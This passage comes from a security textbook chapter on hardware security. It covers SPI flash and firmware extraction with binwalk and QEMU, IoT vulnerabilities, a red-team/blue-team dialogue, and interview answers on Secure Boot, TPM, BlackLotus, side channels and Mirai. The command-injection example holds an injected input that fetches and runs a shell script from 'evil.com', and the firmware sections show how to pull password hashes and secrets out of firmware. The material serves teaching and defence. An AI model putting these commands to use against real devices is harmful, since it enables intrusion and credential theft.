|  - Unique device credentials (not default passwords)              |
|  - Encrypted storage for sensitive data                           |
|  - Firmware signing and encrypted updates                         |
|  - Minimal software footprint (no unused services)                |
|  RISKS: default creds, unencrypted updates, debug ports           |
+-------------------------------------------------------------------+
```

### 6.3 Firmware Extraction and Analysis

Method 1: Download from manufacturer website (start here -- easiest).

Method 2: UART console access -- get a shell, copy files over.

Method 3: SPI flash reading:

```
HARDWARE FIRMWARE EXTRACTION
==============================

1. Identify the flash chip
   - Look for 8-pin SOIC chip labeled Winbond/Macronix/ISSI
   - Example: W25Q128FV = Winbond, 128Mb, SPI flash

2. Attach hardware programmer
   Option A: Remove chip (requires hot air rework station)
     --> Place in SOIC-8 ZIF socket on programmer
   
   Option B: In-circuit (ICSP) -- no removal needed
     --> Use SOIC-8 clip to connect to chip in place
     Hardware: CH341A programmer (~$5)
               Bus Pirate (~$30)
               Raspberry Pi with SPI enabled

3. Read the flash
   flashrom -p ch341a_spi -r firmware.bin
   (reads contents of SPI flash to file on your PC)
```

Firmware Analysis with Binwalk:

```bash
# Analyze firmware structure
binwalk firmware.bin
# Output:
# DECIMAL    HEXADECIMAL    DESCRIPTION
# 0          0x0            LZMA compressed data
# 65536      0x10000        SquashFS filesystem, little endian
# 2097152    0x200000       JFFS2 filesystem data

# Extract everything
binwalk -e firmware.bin
# Creates _firmware.bin.extracted/
# Contains:
#   squashfs-root/        <-- entire Linux filesystem!
#     etc/passwd          <-- user accounts
#     etc/shadow          <-- password hashes to crack
#     usr/sbin/httpd      <-- web server binary
#     etc/config/         <-- configuration files

# Search for interesting items
firmwalker.sh squashfs-root/
# Finds: passwords, private keys, URLs, hardcoded IPs

# QEMU emulation (run firmware without the hardware)
qemu-mips-static -L squashfs-root /usr/sbin/httpd
# Run and test the web server locally
```

### 6.4 Common IoT Vulnerabilities

Hardcoded Credentials:
Manufacturers hardcode default usernames and passwords identical across all devices of a model. Users never change them. Mirai's credential list covers most of them. Some vendors hardcode credentials that cannot be changed at all.

Unencrypted Firmware Updates:
Many devices download firmware updates over plain HTTP without signature verification. Attacker performs MITM, intercepts update request, serves malicious firmware. Device installs it without complaint.

Command Injection in Web Interface:
A router's web interface has a "Ping this IP" field. Developer writes:
  system("ping -c 3 " + user_input)
Attacker enters: 8.8.8.8; wget http://evil.com/shell.sh; sh shell.sh
This exact pattern appears in CVE-2021-20090 (Buffalo routers), CVE-2020-8958, and dozens of CVEs yearly.

UPnP Exposure:
Universal Plug and Play allows local devices to automatically open firewall ports. Many routers wrongly expose UPnP on the WAN interface, allowing internet-facing devices to request arbitrary port forwards. Attackers used this to turn millions of routers into proxies.

### 6.5 OWASP IoT Top 10 (2018)

1. Weak, Guessable, or Hardcoded Passwords
2. Insecure Network Services
3. Insecure Ecosystem Interfaces (web UI, API, mobile app)
4. Lack of Secure Update Mechanism
5. Use of Insecure or Outdated Components
6. Insufficient Privacy Protection
7. Insecure Data Transfer and Storage
8. Lack of Device Management
9. Insecure Default Settings
10. Lack of Physical Hardening

---

## Expert Discussion: Alex and Jordan

Alex is a senior red team engineer with 12 years in hardware hacking and physical security. Jordan is a blue team architect who has spent 10 years building enterprise security programs.

---

Alex: Jordan, I want to start with Secure Boot. Most enterprises I assess think Secure Boot protects them against bootkits. BlackLotus proved that is simply not true. How do you think about this as a defender?

Jordan: It is a real problem. Secure Boot was designed with a specific threat model in mind -- an attacker who tries to drop an unsigned bootloader and run it. BlackLotus did not do that. It abused a legitimately signed Windows boot manager that had a vulnerability in it. The trust was correctly placed in Microsoft, but the signed software was not secure.

Alex: Right. And the fundamental issue is the dbx -- the blocklist. Microsoft had to add the vulnerable Windows Boot Manager hash to the dbx to block BlackLotus. But that process takes months from discovery to deployment. And users have to actually update their dbx. I see enterprises that have dbx databases from 2015 that have never been updated.

Jordan: That is a fair point. We have made it a standard part of our endpoint hardening baseline: verify dbx is current. But here is what worries me more -- the number of legitimate signed bootloaders out there. The Microsoft UEFI CA 2011 signs GRUB, shim, hundreds of third-party bootloaders. If any of those have a vulnerability, an attacker can use that signed vulnerable component to bypass Secure Boot on any machine with that CA in its db.

Alex: The BootHole vulnerability in GRUB (CVE-2020-10713) was exactly that. A buffer overflow in GRUB's config file parser. GRUB is signed by the Microsoft UEFI CA. So an attacker could craft a malicious grub.cfg, trigger the buffer overflow, and execute arbitrary code in the UEFI context. Bypassing Secure Boot completely.

Jordan: The remediation was painful. Had to update the dbx to block old GRUB, update shim, update GRUB. On some systems that broke booting. It took months and many enterprise Linux deployments still have not fully patched it.

Alex: Let's shift to the TPM bus snooping attack. Rop Rijs on the Surface Pro 3 -- soldering clip leads, $30 FPGA, captures the BitLocker VMK. Should enterprises be worried about this?

Jordan: It is a physical access attack, so it requires an attacker to steal the laptop. If an attacker has stolen your laptop, the most likely outcome is they just pull the drive and read it. TPM bus snooping is a significantly more sophisticated attack requiring specialized knowledge and equipment.

Alex: I agree it is not a mainstream threat today. But think about the threat model for laptops in government or law enforcement. The device gets seized, taken to a lab, and someone with specialized skills works on it. That attacker absolutely has the sophistication for bus snooping. The countermeasure is clear: TPM plus PIN. If you require a PIN to unseal the BitLocker key, the bus snooping attack captures an encrypted value that is worthless without the PIN.

Jordan: We rolled out BitLocker with TPM+PIN for all privileged users after the Rijs demonstration. The pushback from end users was significant. People hate pre-boot PINs. But for executives, legal staff, finance -- anyone with sensitive data on a laptop that could be seized -- it is non-negotiable now.

Alex: Speaking of physical attacks -- cold boot attacks. Are organizations actually mitigating these?

Jordan: Honestly? Very few. The RAM encryption solutions exist but are not widely deployed. Most organizations mitigate cold boot through policy: do not leave laptops sleeping in high-risk environments, require shutdown instead of sleep, configure Windows to require password after wake. It reduces the risk window but does not eliminate it.

Alex: What about the IoT problem? I do security assessments of healthcare facilities, and the number of unpatched medical IoT devices is terrifying. Infusion pumps running Windows XP, patient monitors with Telnet enabled, radiology equipment with zero security.

Jordan: Healthcare is the hardest vertical for this. The FDA has regulatory requirements around medical device software -- you cannot just patch a medical device OS; it has to go through a regulatory approval process. So a vulnerability that would take a week to patch on a regular system takes months or years on a medical device, if it ever gets patched at all.

Alex: The segmentation argument. Medical devices should be on an isolated VLAN, no internet access, no cross-network communication except to specific authorized systems. But when I test these environments, the segmentation is a fantasy on paper. The infusion pump is on the same network as the nurses' workstations.

Jordan: Network segmentation for IoT is incredibly difficult in operational environments. People set up a guest WiFi for IoT devices but then need to print from their laptop to a network printer on that segment, so they punch a hole. The isolation degrades over time.

Alex: What is the practical minimum viable IoT security for an organization? Let's say someone cannot replace all their legacy IoT devices immediately.

Jordan: Three things I always push for as a baseline. First, network segmentation with a deny-default policy -- IoT devices in their own VLAN, only communicate with specific cloud endpoints or on-premise servers. Second, vulnerability scanning with IoT-aware tools -- discovery of what devices exist on your network and what ports they expose. Third, an incident response plan specifically for IoT compromise -- assuming a device will be compromised and having a playbook to detect and respond.

Alex: Detection is hard for IoT. These devices run proprietary OS, no agent can be installed, no EDR. You are down to network-level detection -- anomalous outbound connections, unexpected port scanning from the device, unusual data volumes.

Jordan: That is exactly right. This is why I love the network segmentation angle -- if you have a smart thermostat supposed to talk only to api.thermostat-vendor.com and suddenly it starts scanning port 23 on your internal network, that is immediately obvious in your firewall logs. Without segmentation, that activity is lost in the noise of a flat network.

Alex: Supply chain -- how paranoid should a large enterprise actually be about hardware supply chain attacks?

Jordan: For most enterprises, it is not in the top 10 threat actors. If you are a defense contractor, a large financial institution, a government agency -- absolutely in scope. Nation-state adversaries with the sophistication for hardware supply chain attacks are targeting specific high-value organizations, not randomly compromising hardware.

Alex: But the indirect supply chain risk is real for everyone. Even if you are not targeted by a nation-state, you might receive counterfeit equipment from a reseller that does not perform due diligence. We have seen that with counterfeit networking equipment.

Jordan: The practical controls: always buy from authorized distributors, verify hardware integrity on delivery against manufacturer checksums, and for critical infrastructure, consider independent hardware verification programs. Intel Transparent Supply Chain provides cryptographic evidence of where each component was manufactured and what firmware was installed.

Alex: One thing I want to emphasize for defenders: the value of hardware attestation. If you can verify firmware of a device on every boot using TPM measured boot and remote attestation, you get continuous assurance that the device has not been compromised at the firmware level. That is a powerful control that very few organizations implement.

Jordan: We are piloting remote attestation for our server fleet using the TCG RATS architecture. Every server boot, the attestation server receives a TPM quote and verifies it against a known-good measurement database. Deviations trigger an alert. It is the right direction.

Alex: The RATS architecture is brilliant but operationally complex. Maintaining the reference measurement database as firmware updates happen, managing attestation certificates, handling false positives from legitimate updates -- it is a real operational burden.

Jordan: Everything good in security is operationally burdensome. That is why we invest in automation. If the attestation verification is fully automated and exceptions are well-defined, the operational overhead becomes manageable.

Alex: Final thought: for readers who take nothing else from this chapter -- what single hardware security control would you prioritize?

Jordan: Secure Boot with a current dbx, verified and enforced. It is widely available, eliminates the vast majority of bootkit threats, and has a clear maintenance process. Not perfect, as we discussed, but the highest impact-to-effort ratio.

Alex: For me it is UEFI password plus write protection on the SPI flash. An attacker who cannot modify UEFI settings or reflash the firmware is severely limited in persistent attacks. Combine that with Intel Boot Guard and you have a very solid hardware security baseline.

---

## Top 10 Hardware Security Interview Questions

---

### Q1: What is the difference between Secure Boot and Measured Boot, and do they work together?

Answer:

Secure Boot and Measured Boot are complementary but serve different purposes.

Secure Boot is a prevention mechanism. It uses cryptographic signatures to verify that each component in the boot chain is signed by a trusted key before executing it. If a component is unsigned or modified (invalidating its signature), Secure Boot refuses to execute it and halts the boot process. The UEFI maintains a database of trusted certificates (db) and forbidden hashes (dbx). Secure Boot actively blocks untrusted code from running.

Measured Boot is a detection and attestation mechanism. It does not prevent anything from running -- instead, it measures (calculates a hash of) each boot component and records that measurement in the TPM's Platform Configuration Registers (PCRs). The PCR values build up a cryptographic fingerprint of the exact software that ran during boot. These values can later be examined by an attestation server to determine whether the system booted trusted software.

They work together powerfully:
- Secure Boot prevents obviously malicious or unsigned code from running
- Measured Boot provides a verifiable record of what actually ran, even for signed code
- An attacker who finds a way to run signed-but-malicious code (like BlackLotus using a signed vulnerable boot manager) will still be detected by Measured Boot -- the PCR values will differ from expected "good" values

The combination enables remote attestation: a server can request cryptographic proof that a client booted with the expected, unmodified software stack. Used in enterprise zero-trust architectures (Windows Device Health Attestation) and cloud environments (AWS Nitro, Azure Attestation).

---

### Q2: Explain PCR sealing and how it protects BitLocker encryption keys.

Answer:

PCR Sealing is a TPM feature that ties encrypted data to a specific platform state defined by specific PCR values.

How it works for BitLocker:

During BitLocker setup, Windows generates a random Volume Master Key (VMK) that encrypts the drive. Windows instructs the TPM to seal this VMK. Sealing means: encrypt the VMK such that it can only be decrypted when PCR[0], PCR[2], PCR[4], and PCR[7] have these specific values. The PCR values at setup time reflect the legitimate boot chain: specific BIOS version, specific Secure Boot policy, specific bootloader hash.

During subsequent boots, the same software runs, naturally extending the same hashes into the same PCRs. Windows requests the TPM to unseal the VMK -- the TPM checks current PCR values, finds they match the stored policy, and releases the VMK. BitLocker works transparently.

If an attacker modifies the BIOS (to install a UEFI rootkit), PCR[0] changes because the BIOS hash is different. The TPM compares current PCR[0] against the stored policy -- they do not match -- and refuses to unseal the VMK. BitLocker prompts for the recovery key.

TPM plus PIN mode adds a second factor: the VMK is sealed to both PCR values AND a PIN. Even if an attacker can reproduce the exact PCR values, they still need the PIN to unseal the VMK. This defeats the bus snooping attack.

---

### Q3: What is the BlackLotus UEFI bootkit and why was it significant?

Answer:

BlackLotus (discovered early 2023) was the first publicly known UEFI bootkit to successfully bypass Secure Boot on fully patched Windows 11 systems. Its significance: demonstrating that Secure Boot -- the primary defense against bootkits for over a decade -- could be circumvented.

How it worked:

BlackLotus exploited CVE-2022-21894 (Baton Drop), a vulnerability allowing the Secure Boot policy to be bypassed by downgrading to a vulnerable but legitimately signed version of the Windows Boot Manager. Because the vulnerable boot manager was legitimately signed by Microsoft, Secure Boot's signature verification passed -- the boot manager was trusted. But once running, the vulnerable boot manager could be exploited to skip Secure Boot's integrity checks.

Once running, BlackLotus:
1. Installed itself to the EFI System Partition, persisting across OS reinstalls
2. Patched the Windows kernel in memory before it fully loaded
3. Disabled Kernel Patch Protection (PatchGuard) and Driver Signature Enforcement (DSE)
4. Dropped a ring-0 rootkit and an HTTPS-based backdoor
5. Actively blocked remediation attempts by blocking Windows Defender updates

Defenses:
- Microsoft added the vulnerable Windows Boot Manager hashes to the dbx
- Organizations needed to deploy KB5025885 and follow Microsoft's guidance
- Enabling HVCI (Hypervisor-Protected Code Integrity) significantly raises the bar against kernel patching

Significance: Demonstrated that a commercially available UEFI bootkit (sold for approximately $5,000 on underground forums) could defeat the most important boot-time security control deployed globally. Raised awareness that maintaining current dbx databases and monitoring for UEFI-level threats are operational necessities.

---

### Q4: What is a side-channel attack? Give a concrete hardware example.

Answer:

A side-channel attack exploits information leaked by the physical implementation of a cryptographic system, rather than attacking the mathematical algorithm itself. Even mathematically perfect cryptography can be vulnerable if the hardware implementation leaks information about the secret key through observable physical phenomena.

Concrete example -- Differential Power Analysis (DPA) on AES:

AES is mathematically secure -- there is no known way to break AES-128 by attacking the math. However, when a microcontroller computes AES, the electrical current it draws varies depending on the data being processed. Flipping a bit from 0 to 1 consumes slightly more power than maintaining a 0.

Attack procedure:
1. Set up an oscilloscope to measure the microcontroller's current consumption
2. Encrypt 10,000 different known plaintexts and record the power trace for each
3. For each possible value of the first key byte (256 possibilities), predict what the power consumption should be during the first AES round if that were the correct key byte
4. Correlate predictions against actual measured power traces
5. The correct key byte hypothesis correlates highly with measured data; incorrect hypotheses do not
6. Repeat for each key byte (16 total for AES-128)
7. Full 128-bit key recovered -- no mathematical attack needed

The ChipWhisperer platform makes this accessible at a few hundred dollars. What once required $100K lab equipment is now within reach of a curious student.

Countermeasures:
- Masking: perform operations on data XORed with random values, combine results at the end -- power traces become uncorrelated with actual data
- Hiding: insert random delays and dummy operations to de-synchronize traces
- Dual-rail logic: hardware implementation where every 0-to-1 transition is paired with a 1-to-0 transition, equalizing power consumption

---

### Q5: How does a supply chain hardware attack differ from a software supply chain attack, and how do you defend against each?

Answer:

Hardware Supply Chain Attack:
An adversary tampers with physical hardware during manufacturing, shipping, or distribution. The modification could be adding a malicious chip, modifying firmware in a chip at the factory (Equation Group hard drive firmware), intercepting hardware during shipping (NSA Cisco interception per Snowden docs), or substituting counterfeit hardware.

Hardware supply chain attacks are:
- Extremely high-effort and resource-intensive (typically nation-state capability)
- Virtually undetectable without specialized equipment
- Persistent -- survive any software remediation
- Targeted -- not broadcast attacks

Defenses:
- Purchase from authorized, reputable distributors
- Verify hardware against manufacturer firmware checksums on delivery
- Use hardware with attestation capability (Intel Boot Guard, TPM) that cryptographically proves firmware integrity
- For highest-risk deployments: physical inspection, X-ray of boards
- Intel Transparent Supply Chain: factory-recorded firmware hashes verified on delivery

Software Supply Chain Attack:
An adversary compromises software at any point in its development, build, or distribution pipeline. Examples: SolarWinds (malicious code injected into build process), XZ Utils (malicious code added to open source project), typosquatting npm packages.

Software supply chain attacks are:
- Scalable -- one compromised package reaches millions of systems
- Faster to execute than hardware attacks
- Detectable with the right tooling

Defenses:
- Software Bill of Materials (SBOM): inventory of all software components
- Dependency integrity hashes (pip hash checking, npm lockfiles with checksums)
- SLSA framework: hardened build pipelines with signed provenance
- Sigstore: signing and verifying open source software artifacts
- Reproducible builds: verify source code produces identical binaries

---

### Q6: What is the FIPS 140-2 certification hierarchy and why does it matter for key management?

Answer:

FIPS 140-2 (Federal Information Processing Standard 140-2) is the US government standard published by NIST for evaluating cryptographic modules. It defines four security levels:

Level 1: Basic requirements -- only approved cryptographic algorithms must be used. No physical security requirements. Pure software implementations can achieve Level 1.

Level 2: Adds tamper-evidence requirements. Physical components must show evidence of tampering (tamper-evident seals, opaque coatings). Role-based authentication required. Examples: USB security tokens.

Level 3: Tamper resistance -- if physical tampering is detected, the module must zeroize (immediately erase) all critical security parameters including private keys. Physical or logical separation of interfaces. Strong authentication. Examples: Thales Luna HSM, AWS CloudHSM.

Level 4: Environmental protection -- the security boundary must protect against temperature extremes, voltage fluctuations, and radiation. Complete protection envelope. Very few products achieve this level, primarily military and intelligence applications.

Why it matters for key management:

For regulated industries (banking under PCI DSS, healthcare under HIPAA, government agencies), FIPS 140-2 certification is often a compliance requirement. For PKI root CAs, at minimum Level 3 is expected -- if a root CA key can be extracted from the HSM, the entire PKI is compromised.

Practically: Level 3 HSMs ensure that even if an attacker physically steals the HSM, or if the server running the HSM is compromised, the private keys cannot be extracted. A compromised server can use the HSM through its API (if authenticated), but cannot steal the raw key material. The key can only be used, not exfiltrated.

---

### Q7: Describe the Mirai botnet architecture and what security controls would have prevented it.

Answer:

Mirai Architecture:

Scanning module: Each infected device independently scanned the entire IPv4 address space, attempting Telnet connections on ports 23 and 2323. It tried 61 hardcoded credential combinations covering virtually every known default username/password pair for IoT devices.

Command and Control (C2): Infected devices connected to C2 servers over TCP, registered themselves, and waited for attack commands. The C2 infrastructure was hierarchical.

Attack modules: When commanded, bots launched various DDoS attack types: UDP floods, GRE floods, DNS water torture, HTTP layer 7 floods, SYN floods. The October 2016 attack against Dyn DNS reached approximately 1.1 Tbps.

Preventive security controls that would have stopped Mirai:

1. Eliminate default credentials: If every device shipped with a unique, randomly generated password (like modern Wi-Fi passwords), Mirai's 61 credential pairs would have failed on every device.

2. Disable Telnet, enable SSH only: Telnet is cleartext with no brute-force protection. SSH with key-based authentication would have been immune.

3. Network firewall: Consumer routers should not have management interfaces exposed to the WAN. ISPs could have blocked inbound Telnet connections to consumer endpoints.

4. Rate limiting and lockout: Even with weak credentials, implementing login attempt throttling (5 attempts then 30-second lockout) would have made brute-force impractical.

5. IoT regulatory requirements: The UK's Product Security and Telecommunications Infrastructure (PSTI) Act (2024) now bans default passwords on IoT devices. Similar regulations would reduce this attack surface at scale.

---

### Q8: What is Intel Boot Guard and how does it differ from UEFI Secure Boot?

Answer:

UEFI Secure Boot is a firmware-level mechanism. It is implemented in the UEFI firmware code (software running on the SPI flash) and verifies that the OS bootloader is signed by a trusted key. The verification logic itself runs from the UEFI firmware. Problem: if an attacker can modify the UEFI firmware (by reflashing the SPI chip), they can disable or bypass Secure Boot entirely. The verification mechanism itself can be tampered with.

Intel Boot Guard is a hardware-level mechanism. It is implemented in the CPU microcode and Platform Controller Hub (PCH). Verification policies are stored in CPU eFuses -- one-time programmable values set at the factory by the OEM. Before executing any UEFI firmware, the CPU itself verifies that the firmware cryptographic hash matches what is recorded in the eFuses.

The key difference: the verification happens in hardware before any firmware code runs. There is no software that can be tampered with to bypass this check. Even if an attacker replaces the entire SPI flash chip with a malicious chip containing modified UEFI firmware, Boot Guard detects the mismatch and refuses to boot.

eFuse policies:
- Disabled: Boot Guard not enforced
- Verified Boot: Firmware hash verified, boot halted if mismatch
- Measured Boot: Firmware hash measured into TPM
- Both: Verified plus Measured

Combined defense:
- Boot Guard (hardware) verifies UEFI firmware
- UEFI Secure Boot (firmware) verifies OS bootloader
- OS kernel module signing verifies kernel modules
- Application whitelisting verifies applications

Each layer trusts the layer below it, forming a chain of trust anchored in hardware that cannot be bypassed by software.

Limitation: Boot Guard protection depends on the OEM properly enabling it. The MSI data breach in 2023 leaked MSI's Boot Guard private keys, potentially allowing attackers to create modified firmware that Boot Guard would accept on MSI hardware.

---

### Q9: How would you perform IoT firmware analysis, and what would you look for?

Answer:

Firmware Acquisition (in order of effort):
1. Download from manufacturer's website (firmware update file)
2. Capture update traffic via MITM (Wireshark between device and router during update)
3. UART console access -- get a shell, copy flash partition with dd command
4. SPI flash reading: identify flash chip, attach CH341A programmer with SOIC clip, use flashrom to read to file

Initial Analysis with Binwalk:
  binwalk firmware.bin                     -- overview of contents
  binwalk -e firmware.bin                  -- extract filesystem
  binwalk -E firmware.bin                  -- check entropy (high entropy = encrypted)

Filesystem Analysis after extraction:
  cat squashfs-root/etc/passwd             -- user accounts and shells
  cat squashfs-root/etc/shadow             -- password hashes to crack offline
  grep -r "password" squashfs-root/etc/   -- hardcoded passwords in config
  find squashfs-root/ -name "*.pem"        -- private keys
  grep -r "secret" squashfs-root/          -- hardcoded secrets
  ls -la squashfs-root/usr/sbin/           -- identify services running

Binary Analysis for interesting binaries:
  file squashfs-root/usr/sbin/httpd        -- architecture, linking
  strings httpd | grep -i "pass|key|auth"  -- embedded credentials
  Static analysis with Ghidra or Binary Ninja
  Dynamic analysis with QEMU emulation

What to look for:
- Hardcoded credentials: passwords in config files, binary strings with patterns like admin:$1$xyz...
- Private keys: SSL/SSH private keys in /etc/ssl/, /etc/dropbear/
- Default accounts: /etc/passwd entries with hardcoded passwords
- Vulnerable software versions: strings httpd | grep "OpenSSL|version" -- check against CVE databases
- Command injection sinks: CGI scripts using system() with user-controlled input
- Update mechanism: HTTP with no signature verification means the update is hijackable
- Debug functionality: backdoor accounts, hidden URLs, hardcoded SSH keys
- Cloud endpoint credentials: API keys or auth credentials for cloud services embedded in firmware

---

### Q10: What is the harvest now, decrypt later quantum threat and how does post-quantum cryptography address it?

Answer:

The Harvest Now, Decrypt Later (HNDL) Threat:

Current public-key cryptography -- RSA, Elliptic Curve Cryptography, Diffie-Hellman -- relies on mathematical problems that are computationally infeasible for classical computers: factoring large numbers (RSA), solving the discrete logarithm problem (ECC/DH).

A sufficiently large quantum computer running Shor's algorithm would solve these problems in polynomial time, breaking RSA-2048 and ECC-256 essentially instantly compared to the billions of years it would take classically.

The concern: A nation-state can today collect and store encrypted internet traffic -- TLS sessions, VPN traffic, encrypted emails. This costs very little; bandwidth and storage are cheap. When a cryptographically relevant quantum computer (CRQC) becomes available (NIST estimates 2030-2040), the attacker decrypts everything collected years earlier.

Data encrypted today and intercepted by an adversary will eventually be readable. For data needing to remain confidential for 10, 20, or 30 years (government secrets, medical records, trade secrets), this is an active threat today.

Symmetric cryptography (AES) is less affected -- Grover's algorithm offers only a quadratic speedup, effectively halving key length. AES-256 provides approximately 128 bits of security against quantum attack, which remains adequate.

Post-Quantum Cryptography (PQC):

NIST completed its PQC standardization in 2024 with four initial standards:

ML-KEM (FIPS 203, formerly CRYSTALS-Kyber): Key Encapsulation Mechanism based on the hardness of the Module Learning With Errors (MLWE) problem. Replaces ECDH in TLS. Efficient with manageable key sizes. Currently recommended for most use cases.

ML-DSA (FIPS 204, formerly CRYSTALS-Dilithium): Digital signature scheme, also lattice-based. Replaces ECDSA/RSA for signatures. Good performance balance.

SLH-DSA (FIPS 205, formerly SPHINCS+): Hash-based signature scheme. The conservative choice -- security relies only on hash function security, not on any unproven hardness assumption. Larger signatures but extremely well-understood security.

FN-DSA (formerly FALCON): Efficient lattice-based signature with smaller signatures than ML-DSA, but complex implementation prone to side-channel attacks if not carefully implemented.

For hardware security specifically:
- IoT devices and embedded systems need PQC algorithms that work within constrained memory and CPU budgets
- TPM 2.0 will need firmware updates to support PQC algorithms
- Current recommendation: begin PQC migration for systems needing 10+ year confidentiality now
- Use hybrid mode (classical plus PQC) during transition for belt-and-suspenders security
- Signal Protocol migrated to PQC in 2023; Apple iMessage PQ3 (2024) added post-quantum forward secrecy

The migration is a multi-year effort. Organizations should inventory where public-key crypto is used, prioritize data with long confidentiality requirements, and test PQC in hybrid mode today.

---

End of Chapter 27: Hardware Security

Next: Chapter 28 -- Physical Security (access controls, social engineering, lock picking, CCTV, hardware attacks requiring physical access)
